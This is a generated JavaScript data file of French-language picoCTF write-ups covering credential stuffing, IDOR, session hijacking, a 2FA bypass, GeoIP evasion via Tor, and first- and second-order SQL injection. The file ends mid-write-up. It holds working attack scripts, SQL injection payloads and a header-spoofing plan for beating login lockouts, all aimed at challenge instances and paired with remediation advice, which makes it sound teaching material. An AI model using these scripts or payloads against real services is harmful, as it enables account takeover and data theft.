// generated writeup contents; do not edit manually
window.writeupContents = window.writeupContents || {};
writeupContents["Credential Stuffing"] = `# picoCTF - Credential Stuffing (100 pts)

## Résumé

Le challenge fournit un dump de credentials (\`creds-dump.txt\`) et un service bancaire accessible via \`nc\`.
L'objectif est de tester automatiquement les couples \`username;password\` du dump contre le service pour trouver un compte qui a réutilisé ses credentials, puis récupérer le flag.

Flag obtenu:

\`picoCTF{d0nt_r3u5e_cr3d3nt1als_433b090c}\`

Credentials valides trouvés:

\`allen ; talon\`

---

## Fichiers et contexte

- Fichier fourni: \`creds-dump.txt\`
- Taille du dump: 1500 lignes
- Format: \`username;password\`

Exemple:

\`\`\`txt
rora;winner1
birendra;rumble
khalid;sting
\`\`\`

---

## Reconnaissance du service

Connexion au service:

\`\`\`bash
nc crystal-peak.picoctf.net <PORT>
\`\`\`

Bannière observée:

- Prompt \`Username:\`
- Prompt \`Password:\`
- En cas d'échec: \`Invalid username or password\`

Important: le port change quand une nouvelle instance est relancée. Il faut toujours utiliser le port actif affiché par picoCTF.

---

## Stratégie

1. Lire chaque ligne du dump.
2. Envoyer \`username\` puis \`password\` au service.
3. Détecter le succès en cherchant directement \`picoCTF{...}\` dans la réponse.
4. S'arrêter dès le premier hit.

Pourquoi cette détection stricte:

- Certaines réponses réseau peuvent être incomplètes (timeouts, coupures), ce qui peut créer des faux positifs si on se contente de "pas de message d'erreur".
- La détection par regex sur \`picoCTF{\` évite ces erreurs.

---

## Script de résolution (bash)

Commande utilisée:

\`\`\`bash
i=0
while IFS=';' read -r u p; do
  i=$((i+1))
  [ $((i%100)) -eq 0 ] && echo "tried:$i"

  out=$(printf '%s\\n%s\\n' "$u" "$p" | timeout 5 nc crystal-peak.picoctf.net 65062)

  if printf '%s' "$out" | rg -q 'picoCTF\\{'; then
    echo "HIT $u;$p"
    printf '%s\\n' "$out"
    break
  fi
done < creds-dump.txt
\`\`\`

Notes:

- \`timeout 5\` évite de bloquer sur une connexion lente.
- \`rg\` est utilisé pour matcher rapidement le flag.
- Le \`tried:<n>\` sert de progression.

---

## Sortie finale observée

Extrait utile:

\`\`\`txt
HIT allen;talon
...
Authenticating...
Welcome allen!
picoCTF{d0nt_r3u5e_cr3d3nt1als_433b090c}
\`\`\`

---

## Ce qui pouvait piéger

- Prendre un faux hit à cause d'une réponse tronquée.
- Lancer trop de connexions en parallèle et provoquer des résultats ambigus.
- Oublier de changer le port après redémarrage de l'instance.

---

## Conclusion

Le challenge illustre une mauvaise pratique classique: la réutilisation de mots de passe entre services.
Un simple dump externe + automatisation de login suffit à compromettre un autre compte.
`
writeupContents["Hashtag"] = `# picoCTF - Hashgate (Web, 100 pts) Writeup

## Informations du challenge

- **Nom**: Hashgate  
- **Catégorie**: Web Exploitation  
- **Points**: 100  
- **Auteur**: Yahaya Meddy  
- **Objectif**: Accéder au profil admin et récupérer le flag.

Description clé: le portail redirige vers un profil après login, et un indice mentionne qu’un contrôle d’ID est fait via une **fonction à sens unique** (hash).

---

## Reconnaissance initiale

En ouvrant la page d’accueil, le code HTML contient un commentaire intéressant:

\`\`\`html
 Email: guest@picoctf.org Password: guest
\`\`\`

Donc on teste un login avec ces identifiants:

\`\`\`bash
curl -s -i -X POST http://crystal-peak.picoctf.net:50545/login \\
  -H 'Content-Type: application/json' \\
  --data '{"email":"guest@picoctf.org","password":"guest"}'
\`\`\`

Réponse observée:

\`\`\`http
HTTP/1.1 302 Found
Location: /profile/user/e93028bdc1aacdfb3687181f2031765d
\`\`\`

Le profil utilisateur est donc consulté via:

\`\`\`text
/profile/user/<hash>
\`\`\`

---

## Analyse du mécanisme de hash

Le hash \`e93028bdc1aacdfb3687181f2031765d\` ressemble à un MD5.

Vérification:

\`\`\`bash
printf 3000 | md5
\`\`\`

Résultat:

\`\`\`text
e93028bdc1aacdfb3687181f2031765d
\`\`\`

Le profil guest confirme l’ID:

\`\`\`bash
curl -s http://crystal-peak.picoctf.net:50545/profile/user/e93028bdc1aacdfb3687181f2031765d
\`\`\`

Réponse:

\`\`\`text
Access level: Guest (ID: 3000). Insufficient privileges to view classified data...
\`\`\`

Conclusion: l’application fait correspondre des utilisateurs via **\`md5(id)\`**.

---

## Vulnérabilité exploitée: IDOR + identifiants prédictibles

Le contrôle d’accès repose sur une valeur URL prédictible (\`md5(id)\`), sans vérification d’autorisation liée à la session.

Conséquence:
- Si on devine l’ID d’un autre utilisateur
- et qu’on calcule son MD5
- on peut lire son profil directement.

C’est un cas classique d’**IDOR** (Insecure Direct Object Reference).

---

## Exploitation

Après énumération des IDs valides proches de \`3000\`, l’ID admin trouvé est \`3013\`.

Calcul du hash:

\`\`\`bash
printf 3013 | md5
\`\`\`

Résultat:

\`\`\`text
4110a1994471c595f7583ef1b74ba4cb
\`\`\`

Accès au profil admin:

\`\`\`bash
curl -s http://crystal-peak.picoctf.net:50545/profile/user/4110a1994471c595f7583ef1b74ba4cb
\`\`\`

Réponse:

\`\`\`text
Welcome, admin! Here is the flag: picoCTF{id0r_unl0ck_69c48f4b}
\`\`\`

---

## Flag

\`\`\`text
picoCTF{id0r_unl0ck_69c48f4b}
\`\`\`

---

## Pourquoi ça casse la sécurité

- Un hash (MD5/SHA/etc.) n’est **pas** un mécanisme d’autorisation.
- Si l’entrée est petite/prédictible (ID numérique), le hash est bruteforcable.
- L’application doit vérifier que l’utilisateur courant a le droit d’accéder à la ressource demandée.

---

## Remédiation (côté défense)

- Vérifier l’autorisation côté serveur sur chaque ressource (\`owner == session_user\` ou rôle admin).
- Utiliser des identifiants non prédictibles (UUID aléatoires), en plus des contrôles d’accès.
- Ne jamais considérer “obfuscation par hash” comme une sécurité.

`
writeupContents["Old Session"] = `# Old Sessions - Writeup detaille

## Informations du challenge
- Nom: \`Old Sessions\`
- Plateforme: picoCTF
- Type: Web / Session Management
- Points: \`100\`
- Auteur: \`David Gaviria\`
- URL cible: \`http://dolphin-cove.picoctf.net:59628/login\`

## Resume rapide
L'application conserve des sessions tres longues (cookie \`session\` avec expiration en 2057) et expose en plus une page interne \`/sessions\` qui liste les identifiants de session de plusieurs utilisateurs, y compris \`admin\`.

En reutilisant le cookie de session admin dans le navigateur, on accede au compte admin sans mot de passe et le flag apparait sur la page d'accueil.

Flag:

\`picoCTF{s3t_s3ss10n_3xp1rat10n5_51c526ab}\`

## Analyse du contexte
Le scenario du challenge insiste sur:
- un utilisateur qui ne se deconnecte pas,
- une session qui ne expire jamais,
- l'utilisation de l'inspecteur navigateur et des cookies.

Ces indices orientent vers une attaque de type **session hijacking**:
1. recuperer un cookie de session valide;
2. l'injecter dans son propre navigateur;
3. profiter de la session active de la victime (ici admin).

## Reconnaissance

### 1) Observation des routes
Apres connexion avec un compte test, la page principale contient un commentaire:

\`Hey I found a strange page at /sessions\`

Ce message sert d'indice principal.

### 2) Verification de la politique de cookie
Le serveur repond avec un cookie persistant:
- nom: \`session\`
- attribut: \`Expires=Thu, 15 Nov 2057 ...\`
- \`HttpOnly\`
- \`Path=/\`

Le probleme n'est pas seulement la duree longue, mais surtout l'exposition d'identifiants de sessions actives.

## Exploitation pas a pas

### Etape 1 - Creer un compte utilisateur standard
Depuis \`/register\`, creation d'un compte test puis connexion sur \`/login\`.

### Etape 2 - Ouvrir la page cachee \`/sessions\`
Une fois authentifie, visiter:

\`http://dolphin-cove.picoctf.net:59628/sessions\`

La page retourne une liste de sessions en clair, par exemple:
- \`session:64fF45fAqoAu2hvXwwgKLcoUFJsr6HLLoljlpHaEN-Q, {'key': 'admin'}\`

On identifie donc directement la session associee a \`admin\`.

### Etape 3 - Remplacer son cookie local par celui d'admin
Dans DevTools (Application/Storage -> Cookies):
1. selectionner le domaine \`dolphin-cove.picoctf.net\`;
2. editer la valeur de \`session\`;
3. coller la valeur admin:

\`64fF45fAqoAu2hvXwwgKLcoUFJsr6HLLoljlpHaEN-Q\`

4. rafraichir la page \`/\`.

### Etape 4 - Recuperer le flag
La session est reconnue comme \`admin\` et la page affiche:

\`picoCTF{s3t_s3ss10n_3xp1rat10n5_51c526ab}\`

## Verification via curl (optionnel)
On peut valider l'exploitation sans navigateur:

\`\`\`bash
curl -s -i -H "Cookie: session=64fF45fAqoAu2hvXwwgKLcoUFJsr6HLLoljlpHaEN-Q" \\
  http://dolphin-cove.picoctf.net:59628/
\`\`\`

Dans la reponse HTML, on voit:
- \`Welcome <em>admin</em>\`
- puis la balise contenant le flag.

## Cause racine
Failles combinees:
1. **Divulgation d'informations sensibles**: endpoint \`/sessions\` expose des IDs de session.
2. **Session lifetime excessive**: cookies quasiment permanents.
3. **Absence de rotation stricte des sessions** et hygiene insuffisante cote serveur.

## Impact securite
- compromission complete de comptes utilisateurs;
- escalade de privileges (prise de controle admin);
- acces non autorise persistant sans credentials.

## Remediation recommandee
1. Supprimer immediatement tout endpoint de debug (\`/sessions\`) en production.
2. Configurer une expiration courte des sessions (idle timeout + absolute timeout).
3. Invalider les sessions a la deconnexion et apres changements sensibles.
4. Regenerer l'ID de session apres login (session rotation).
5. Activer \`Secure\`, \`HttpOnly\`, \`SameSite\` de facon stricte selon le contexte.
6. Mettre en place une journalisation et alerte sur reutilisation anormale de sessions.

## Conclusion
Le challenge demontre un cas classique de **session hijacking**: une session admin divulguee et non expiree permet un contournement complet de l'authentification. L'attaque est simple, rapide et realiste sur une application mal securisee.

`
writeupContents["NoFA"] = `# picoCTF - No FA (200 pts)

Auteur du challenge: \`Darkraicg492\`  
Catégorie: \`Web\`  
Instance: \`http://foggy-cliff.picoctf.net:52076\`

## Résultat

Flag obtenu:

\`\`\`text
picoCTF{n0_r4t3_n0_4uth_487507fc}
\`\`\`

---

## 1. Fichiers fournis

Le challenge donne:

- Le code de l’application (\`app.py\`)
- Une base SQLite leakée (\`users.db\`)

Objectif: se connecter en \`admin\` et récupérer le flag.

---

## 2. Analyse du code

Dans \`app.py\`:

1. La connexion vérifie:
   - \`username\`
   - \`sha256(password)\` comparé au hash en base
2. Si \`two_fa\` est activé:
   - un OTP 4 chiffres est généré (\`random.randint(1000,9999)\`)
   - OTP stocké en **session Flask**:
     - \`session['otp_secret'] = otp\`
     - \`session['otp_timestamp'] = time.time()\`
3. Le \`/two_fa\` compare l’OTP utilisateur à \`session['otp_secret']\`

Point clé sécurité:

- Flask session par défaut = cookie **signé** côté client, pas chiffré.
- Donc le contenu est lisible si on récupère le cookie \`session\`.

---

## 3. Exploitation de la fuite (\`users.db\`)

Extraction de l’utilisateur admin:

\`\`\`sql
select username, password, two_fa from users where username='admin';
\`\`\`

Hash admin récupéré:

\`\`\`text
c20fa16907343eef642d10f0bdb81bf629e6aaf6c906f26eabda079ca9e5ab67
\`\`\`

Indice du challenge: \`rockyou rockyou rockyou\` + “What happens when there's no salt?”

Le hash est du SHA-256 sans salt, donc crackable par dictionnaire.  
Avec \`rockyou\`, le mot de passe trouvé est:

\`\`\`text
apple@123
\`\`\`

---

## 4. Contournement 2FA

### 4.1 Login admin

On envoie:

\`\`\`http
POST /login
username=admin&password=apple@123
\`\`\`

Le serveur répond en redirigeant vers \`/two_fa\` et renvoie un cookie \`session\`.

### 4.2 Lecture de l’OTP dans le cookie session

Le cookie Flask contient un payload JSON signé:

- signé => intégrité
- non chiffré => lisible

En décodant le cookie, on lit:

- \`otp_secret\`
- \`otp_timestamp\`
- \`username\`

Donc on récupère directement le code OTP sans brute force.

### 4.3 Validation 2FA

On soumet l’OTP extrait:

\`\`\`http
POST /two_fa
otp=<otp_secret>
\`\`\`

Puis on accède à \`/\` avec la session authentifiée, qui affiche le flag pour \`admin\`.

---

## 5. Script de reproduction (PoC)

\`\`\`python
import subprocess, re, json, base64, zlib
from urllib.parse import unquote

base='http://foggy-cliff.picoctf.net:52076'
jar='/tmp/nofa.cookies'
headers='/tmp/nofa.headers'
body='/tmp/nofa.body'

subprocess.run(f"curl -sS -c {jar} -o /dev/null '{base}/login'", shell=True, check=False)
subprocess.run(
    f"curl -sS -D {headers} -c {jar} -b {jar} -o {body} -X POST '{base}/login' "
    f"-H 'Content-Type: application/x-www-form-urlencoded' "
    f"--data 'username=admin&password=apple%40123'",
    shell=True, check=False
)

hdr=open(headers).read()
m=re.search(r'Set-Cookie:\\\\s*session=([^;\\\\r\\\\n]+)', hdr, re.I)
session=unquote(m.group(1))

parts=session.split('.')
compressed=session.startswith('.')
data_b64=parts[1] if compressed else parts[0]

def b64u_decode(x):
    x += '=' * (-len(x) % 4)
    return base64.urlsafe_b64decode(x.encode())

raw=b64u_decode(data_b64)
if compressed:
    raw=zlib.decompress(raw)

payload=json.loads(raw)
otp=payload['otp_secret']
print('OTP:', otp)

subprocess.run(
    f"curl -sS -D {headers} -c {jar} -b {jar} -o {body} -X POST '{base}/two_fa' "
    f"-H 'Content-Type: application/x-www-form-urlencoded' --data 'otp={otp}'",
    shell=True, check=False
)

html=subprocess.run(
    f"curl -sS -c {jar} -b {jar} '{base}/'",
    shell=True, check=False, capture_output=True, text=True
).stdout

flag=re.search(r'picoCTF\\\\{[^}]+\\\\}', html).group(0)
print(flag)
\`\`\`

---

## 6. Pourquoi ça marche (root cause)

Deux faiblesses combinées:

1. **Password hashing faible**: SHA-256 direct sans salt/pepper => crack offline facile avec leak DB.
2. **2FA mal implémentée**: OTP stocké côté client (session cookie Flask lisible), ce qui annule la valeur du second facteur.

Le 2FA doit rester serveur-side (DB/Redis), jamais exposé au client.

---

## 7. Mesures correctives (hardening)

- Stocker les mots de passe avec \`Argon2id\` ou \`bcrypt\` + salt unique.
- OTP généré et stocké uniquement côté serveur.
- Expiration stricte + limitation de tentatives OTP + rate limit IP/compte.
- Journalisation et alerting sur échecs successifs.
- Optionnel: passer à TOTP standard (RFC 6238) au lieu d’OTP maison.

---

## 8. TL;DR

- Leak DB -> hash admin cracké via rockyou -> \`apple@123\`
- Login admin -> récupération cookie session
- Décodage cookie -> lecture \`otp_secret\`
- Submit OTP -> session admin validée
- Flag récupéré: \`picoCTF{n0_r4t3_n0_4uth_487507fc}\`

`
writeupContents["NorthSouth"] = `# Writeup - North-South

## Informations du challenge

- Auteur: \`Darkraicg492\`
- Description: un service est protege par un routage geographique. Seules les requetes provenant d'une region precise sont envoyees vers le vrai backend contenant le flag.
- Instance resolue: \`http://lonely-island.picoctf.net:55193/\`
- Flag: \`picoCTF{g30_b453d_r0u71n9_f5fdfacd}\`

## Observation initiale

En visitant l'URL du challenge, la page repond simplement:

\`\`\`html
<h1>Welcome!!</h1>
<p>No flag in this region!</p>
\`\`\`

Cette phrase indique clairement que:

1. le service fonctionne,
2. le flag existe probablement sur un autre backend,
3. l'acces depend de la localisation geographique percue par le serveur.

Le challenge fournit aussi la configuration Nginx complete. C'est l'element cle de la resolution.

## Analyse du fichier Nginx

Le fichier [nginx.conf](/Users/wizard/Desktop/picot/web/northsouth/nginx.conf) contient:

\`\`\`nginx
load_module /usr/lib/nginx/modules/ngx_http_geoip2_module.so;

worker_processes 1;
events { worker_connections 1024; }

http {
    include       mime.types;
    default_type  application/octet-stream;

    geoip2 /etc/nginx/GeoLite2-Country.mmdb {
        auto_reload 5m;
        $geoip2_data_country_code default=ZZ country iso_code;
    }

    upstream north {
        server 127.0.0.1:8000;
    }

    upstream south {
        server 127.0.0.1:9000;
    }

    server {
        listen 80;

        location / {
            if ($geoip2_data_country_code = IS) {
                proxy_pass http://south;
            }

            proxy_pass http://north;
        }
    }
}
\`\`\`

### Ce que cela signifie

- Nginx charge le module \`geoip2\`.
- Il utilise la base \`GeoLite2-Country.mmdb\` pour determiner le pays de l'adresse IP cliente.
- La variable \`$geoip2_data_country_code\` contient le code ISO du pays detecte.
- Si ce code vaut \`IS\`, alors la requete est envoyee vers l'upstream \`south\`.
- Sinon, la requete est envoyee vers \`north\`.

### Point important

Le code \`IS\` correspond a **l'Islande**.

Autrement dit:

- backend \`north\` = backend public / leurre,
- backend \`south\` = backend reel avec le flag,
- condition d'acces = apparaitre comme un client situe en Islande.

Le nom des upstreams (\`north\` et \`south\`) est volontairement trompeur. Ce qui compte n'est pas le nom, mais bien la condition GeoIP sur \`IS\`.

## Hypothese d'exploitation

Le serveur ne demande aucune authentification particuliere. Il fait seulement un routage base sur la geolocalisation IP.

L'idee est donc simple:

1. faire sortir notre trafic via une IP islandaise,
2. envoyer la requete HTTP au challenge,
3. laisser Nginx nous router vers le backend \`south\`,
4. recuperer le flag.

## Tentatives classiques

Avant de passer a Tor, on peut penser a plusieurs contournements:

- falsifier \`X-Forwarded-For\`,
- falsifier \`X-Real-IP\`,
- envoyer des headers de geolocalisation,
- tester un changement de \`Host\`.

Dans ce challenge, ces approches ne suffisaient pas. La decision etait prise a partir de l'IP source vue par Nginx via GeoIP, donc il fallait **reellement** sortir depuis une adresse IP islandaise.

## Solution retenue: Tor avec sortie en Islande

La methode la plus pratique consiste a utiliser Tor en forcant les noeuds de sortie vers l'Islande.

Configuration Tor utilisee:

\`\`\`torrc
ExitNodes {IS}
StrictNodes 1
SocksPort 9052
Log notice file /tmp/tor_iceland.log
\`\`\`

### Role de chaque directive

- \`ExitNodes {IS}\`: demande un noeud de sortie en Islande.
- \`StrictNodes 1\`: force Tor a respecter ce choix.
- \`SocksPort 9052\`: ouvre un proxy SOCKS local sur le port \`9052\`.
- \`Log notice file ...\`: permet de verifier le bootstrap.

Ensuite, il suffit d'envoyer la requete avec \`curl\` via ce proxy SOCKS:

\`\`\`bash
curl -s --proxy socks5h://127.0.0.1:9052 http://lonely-island.picoctf.net:55193/
\`\`\`

L'option \`socks5h\` est utile car elle fait aussi passer la resolution DNS par Tor.

## Script d'exploitation

Le script final utilise pour resoudre le challenge est [iceland_fetch.sh](/Users/wizard/Desktop/picot/web/northsouth/iceland_fetch.sh).

### Contenu

\`\`\`bash
#!/bin/bash
set -euo pipefail

TARGET="\${1:-http://lonely-island.picoctf.net:55193/}"
TORRC="/tmp/torrc_iceland"
LOGFILE="/tmp/tor_iceland.log"

if ! command -v tor >/dev/null 2>&1; then
    echo "[!] tor est introuvable dans le PATH."
    exit 1
fi

echo "[*] Configuration Tor — exit nodes IS uniquement..."
cat > "$TORRC" << TORRC
ExitNodes {IS}
StrictNodes 1
SocksPort 9052
Log notice file $LOGFILE
TORRC

pkill -f "tor -f $TORRC" 2>/dev/null || true
rm -f "$LOGFILE"
sleep 1

tor -f "$TORRC" &
TOR_PID=$!

echo "[*] Attente bootstrap Tor..."
for i in $(seq 1 60); do
    if grep -q "Bootstrapped 100%" "$LOGFILE" 2>/dev/null; then
        echo "[*] Tor pret ! (\${i}s)"
        break
    fi
    sleep 1
    echo -n "."
done
echo ""

if ! grep -q "Bootstrapped 100%" "$LOGFILE" 2>/dev/null; then
    echo "[!] Tor n'a pas demarre. Log:"; cat "$LOGFILE"
    kill $TOR_PID 2>/dev/null; exit 1
fi

echo "[*] Envoi de la requete (socks5h)..."
result=$(curl -s --proxy socks5h://127.0.0.1:9052 --max-time 30 "$TARGET")
echo "$result"
echo ""
echo "[*] Flag:"
echo "$result" | grep -o 'picoCTF{[^}]*}'

kill $TOR_PID 2>/dev/null
\`\`\`

## Petit bug corrige pendant l'exploitation

La premiere version du script quittait immediatement apres:

\`\`\`bash
[*] Configuration Tor — exit nodes IS uniquement...
\`\`\`

Cause:

- le script utilisait \`set -e\`,
- la commande \`pkill -f "tor -f $TORRC"\` retourne un code non nul s'il n'existe aucun processus Tor correspondant,
- donc le script s'arretait avant meme de lancer Tor.

Correction:

\`\`\`bash
pkill -f "tor -f $TORRC" 2>/dev/null || true
\`\`\`

J'ai aussi ajoute un test explicite pour afficher un message clair si \`tor\` n'est pas installe:

\`\`\`bash
if ! command -v tor >/dev/null 2>&1; then
    echo "[!] tor est introuvable dans le PATH."
    exit 1
fi
\`\`\`

## Execution

Commande:

\`\`\`bash
bash /Users/wizard/Desktop/picot/web/northsouth/iceland_fetch.sh
\`\`\`

Sortie observee:

\`\`\`text
[*] Configuration Tor — exit nodes IS uniquement...
[*] Attente bootstrap Tor...
...
[*] Tor pret ! (19s)

[*] Envoi de la requete (socks5h)...
<!DOCTYPE html>
<html>
    ...
<h1>Welcome!!</h1>
<p>picoCTF{g30_b453d_r0u71n9_f5fdfacd}</p>
...

[*] Flag:
picoCTF{g30_b453d_r0u71n9_f5fdfacd}
\`\`\`

## Pourquoi cela fonctionne

Quand la requete part via Tor avec un noeud de sortie islandais:

1. le serveur voit une IP source localisee en Islande,
2. GeoIP assigne \`IS\` a \`$geoip2_data_country_code\`,
3. la condition Nginx est satisfaite,
4. la requete est proxyfiee vers \`http://south\`,
5. le backend reel renvoie le flag.

Sans IP islandaise:

1. la condition \`if ($geoip2_data_country_code = IS)\` echoue,
2. la requete part vers \`http://north\`,
3. on obtient seulement \`No flag in this region!\`.

## Conclusion

Le challenge ne demandait pas une injection, ni un bypass d'authentification, ni une faille applicative complexe. Il fallait simplement comprendre que:

- la logique de securite reposait entierement sur la geolocalisation IP,
- la configuration Nginx indiquait precisement le pays attendu,
- une sortie Tor en Islande suffisait pour atteindre le bon backend.

## Flag final

\`\`\`text
picoCTF{g30_b453d_r0u71n9_f5fdfacd}
\`\`\`
`
writeupContents["OrderOrder"] = `# Writeup — ORDER ORDER (Second Order SQLi)

## Résumé
Cette instance « Expense Tracker » (Flask + SQLite) est vulnérable à une **injection SQL de second ordre** via le champ \`username\` lors de l’inscription.  
Les requêtes d’insertion sont paramétrées, mais **le \`username\` stocké en base est réutilisé plus tard** dans la génération d’un rapport CSV, où il est concaténé directement dans une requête SQL.  
En injectant une charge SQL lors de l’inscription, puis en déclenchant la génération du rapport, la charge est **exécutée a posteriori** et son résultat apparaît dans le CSV.

## Vulnérabilité
Le flux vulnérable est typiquement :

\`\`\`sql
SELECT description, amount, date
FROM expenses
WHERE username = '<username>'
\`\`\`

Le \`username\` provient de la base de données (donné « confiant »), mais il **n’est pas paramétré** au moment de cette requête.  
On peut donc y injecter une expression \`UNION SELECT\` et forcer le retour de données arbitraires.

## Conditions d’exploitation
Le rapport est généré uniquement s’il existe au moins une dépense pour l’utilisateur.  
Il faut donc :
1. S’inscrire avec un \`username\` malicieux (charge SQL).
2. Se connecter avec ce même \`username\`.
3. Ajouter une dépense.
4. Générer un rapport.
5. Récupérer le CSV depuis l’Inbox.

## Exploitation pas à pas

### 1) Enumération des tables
**Payload \`username\` :**
\`\`\`
' UNION SELECT group_concat(tbl_name),2,'x' FROM sqlite_master--
\`\`\`

**But :** lister les tables SQLite via \`sqlite_master\`.  
Le résultat apparaît dans le CSV, par exemple :
\`\`\`
users,sqlite_sequence,expenses,reports,inbox,aDNyM19uMF9mMTRn
\`\`\`

La table inconnue \`aDNyM19uMF9mMTRn\` est suspecte.

### 2) Récupération du schéma de la table suspecte
**Payload \`username\` :**
\`\`\`
' UNION SELECT sql,2,'x' FROM sqlite_master WHERE tbl_name='aDNyM19uMF9mMTRn'--
\`\`\`

**Résultat :**
\`\`\`
CREATE TABLE aDNyM19uMF9mMTRn (
    name TEXT PRIMARY KEY,
    value TEXT NOT NULL
)
\`\`\`

### 3) Extraction du flag
**Payload \`username\` :**
\`\`\`
' UNION SELECT group_concat(value),2,'x' FROM aDNyM19uMF9mMTRn--
\`\`\`

Le CSV retourne directement la valeur :
\`\`\`
picoCTF{s3c0nd_0rd3r_1t_1s_30dc1ce8}
\`\`\`

## Exemple d’enchaînement HTTP (résumé)
1. \`POST /signup\` avec le \`username\` injecté.
2. \`POST /login\` avec le même \`username\`.
3. \`POST /expenses\` avec une dépense minimale.
4. \`POST /generate_report\`.
5. \`GET /inbox\` puis \`GET /download_report/<id>\`.

## Pourquoi ça marche
Même si l’application utilise des requêtes paramétrées lors de l’insertion,  
elle **réutilise ensuite ces données sans paramétrage** dans une autre requête SQL.  
Le \`username\` est donc injecté “proprement” à l’étape 1, puis **exécuté à l’étape 2** : c’est l’essence d’une **Second Order SQL Injection**.

## Correctif recommandé
- **Toujours** utiliser des requêtes paramétrées, même pour les données issues de la base.  
- Ne jamais concaténer des chaînes utilisateur dans des requêtes SQL.  
- Mettre en place des validations fortes côté serveur (longueur, caractères autorisés).
`
writeupContents["SecretbOX"] = `# Secret Box (picoCTF) - Writeup detaille

## Informations du challenge
- Nom: \`Secret Box\`
- Categorie: Web Exploitation
- Points: \`200\`
- Objectif: recuperer le secret de l'admin (le flag)

## Enonce (resume)
L'application presente un coffre-fort de secrets avec authentification utilisateur.
Le challenge suggere fortement une SQL injection.

## Reconnaissance
En visitant l'application, on observe:
- une page d'accueil avec \`Log In\` et \`Sign Up\`
- un espace utilisateur apres connexion
- une route de creation de secret: \`/secrets/create\`

Le dossier fourni contient le code source (\`source.tar.gz\`), ce qui permet une verification precise de la vulnérabilité.

## Analyse du code source

### 1) Base de donnees
Dans \`src/source/db/initdb.sql\`:
- table \`users\`
- table \`tokens\`
- table \`secrets\`
- utilisateur admin pre-cree avec ID fixe:
\`e2a66f7d-2ce6-4861-b4aa-be8e069601cb\`
- un secret admin stocke dans \`secrets\`

### 2) Point vulnerable
Dans \`src/source/app/src/server.js\`, route \`POST /secrets/create\`:

\`\`\`js
const content = req.body.content;
const query = await db.raw(
  \`INSERT INTO secrets(owner_id, content) VALUES ('\${userId}', '\${content}')\`
);
\`\`\`

\`content\` est injecte directement dans la requete SQL sans parametres prepares.
Donc SQL injection possible (stacked queries).

## Strategie d'exploitation
Objectif: copier le secret de l'admin dans notre propre liste de secrets pour l'afficher sur \`/\`.

Contrainte:
- \`secrets.owner_id\` est une cle etrangere vers \`users.id\`.
- il faut donc inserer avec un \`owner_id\` valide (notre UUID utilisateur), pas un simple username.

Solution:
1. Creer un compte.
2. Se connecter pour obtenir le cookie \`auth_token\`.
3. Extraire ce token.
4. Injecter une requete qui:
   - ferme la valeur \`content\`
   - lance un \`INSERT ... SELECT\`
   - recupere notre \`user_id\` via \`tokens.id = auth_token\`
   - copie \`content\` du secret admin vers notre compte.

## Exploit (concept)

Payload injecte dans \`content\`:

\`\`\`sql
x');
INSERT INTO secrets(owner_id, content)
SELECT
  (SELECT user_id FROM tokens WHERE id='<AUTH_TOKEN>'),
  content
FROM secrets
WHERE owner_id='e2a66f7d-2ce6-4861-b4aa-be8e069601cb';
--
\`\`\`

La requete finale executee par le serveur devient:
1. \`INSERT\` legitime (avec \`x\`)
2. notre \`INSERT ... SELECT\` malveillant
3. commentaire \`--\` pour ignorer le reste.

## Validation
Apres injection, un rafraichissement de \`/\` affiche le secret admin dans nos secrets.
Extraction du motif \`picoCTF{...}\` depuis la page:

\`\`\`text
picoCTF{sq1_1nject10n_0f72a7ec}
\`\`\`

## Flag

\`picoCTF{sq1_1nject10n_0f72a7ec}\`

## Pourquoi ca marche
- concatenation SQL non securisee (\`'\${content}'\`)
- absence de requetes parametrees
- privileges applicatifs suffisants pour lire/inserer dans \`secrets\`
- DB/driver accepte les stacked queries dans ce contexte

## Correctifs recommandes
1. Utiliser des requetes parametrees partout.
2. Eviter \`db.raw\` avec interpolation de chaines.
3. Ajouter une validation stricte des entrees utilisateur.
4. Utiliser un compte DB avec privileges minimaux.
5. Mettre en place des tests de securite (SAST/DAST) sur les routes sensibles.

## Exemple de patch securise (idee)

Au lieu de:

\`\`\`js
db.raw(\`INSERT INTO secrets(owner_id, content) VALUES ('\${userId}', '\${content}')\`)
\`\`\`

Faire:

\`\`\`js
await db('secrets').insert({
  owner_id: userId,
  content: content
});
\`\`\`

ou en SQL parametre:

\`\`\`js
await db.raw(
  'INSERT INTO secrets(owner_id, content) VALUES (?, ?)',
  [userId, content]
);
\`\`\`

`
writeupContents["Fool the Lockout"] = `# Fool the Lockout - Writeup detaille

## Informations du challenge
- Nom: \`Fool the Lockout\`
- Type: Web Exploitation
- Points: \`200\`
- Auteur: \`David Gaviria\`
- Objectif: contourner une protection anti brute-force basee sur l'IP pour retrouver le couple \`username/password\` valide, se connecter, puis recuperer le flag.

## Enonce resume
L'application propose une page de login avec limitation de tentatives. Si trop d'essais echouent, l'IP est temporairement bloquee. On recoit:
- le code source serveur,
- une liste de usernames/passwords (credential dump),
- une instance de challenge en cours d'execution.

Le serveur croit que cette protection rend le brute-force impossible.

## Fichiers fournis
- \`app.py\`: code Flask de l'application.
- \`creds-dump.txt\`: liste de couples \`username;password\` candidats.

## Analyse du code source

### 1) Mecanisme de limitation
Dans \`app.py\`, la logique de rate limit est geree par:
- \`request_rates\` (dictionnaire en memoire),
- \`MAX_REQUESTS = 10\`,
- \`EPOCH_DURATION = 30\` secondes,
- \`LOCKOUT_DURATION = 120\` secondes.

Chaque requete POST vers \`/login\` incremente un compteur associe a **l'adresse IP cliente**.
Si \`num_requests > MAX_REQUESTS\`, l'IP est verrouillee pendant \`LOCKOUT_DURATION\`.

### 2) Point critique
La cle du stockage est:
\`\`\`python
client_ip = request.remote_addr
\`\`\`
Donc le blocage est strictement **IP-based**.

Dans une infra reverse proxy/CDN mal configuree, \`request.remote_addr\` peut etre influence indirectement par des entetes (ou etre trop confiant dans l'origine). Meme sans impact infra profond, la defense ne s'appuie pas sur un identifiant robuste (compte, session forte, device fingerprint, etc.), seulement sur une IP qui peut etre contournee.

### 3) Condition de succes login
Sur \`/login\`:
- si credentials invalides: message d'erreur,
- si valides: \`session["user"] = user\` puis redirection vers \`/\`.

Sur \`/\`, si authentifie, la page lit et affiche le flag depuis:
\`\`\`python
/challenge/flag.txt
\`\`\`

## Strategie d'exploitation
1. Tester automatiquement tous les couples du dump.
2. A chaque tentative, changer l'IP apparente (rotation d'entetes type \`X-Forwarded-For\`, \`X-Real-IP\`, \`Client-IP\`).
3. Detecter un login valide via code HTTP de redirection (\`302\` vers \`/\`).
4. Reutiliser la session et acceder a \`/\`.
5. Extraire \`picoCTF{...}\` de la reponse.

## Script utilise
Un script \`solve.py\` a ete ecrit pour automatiser:
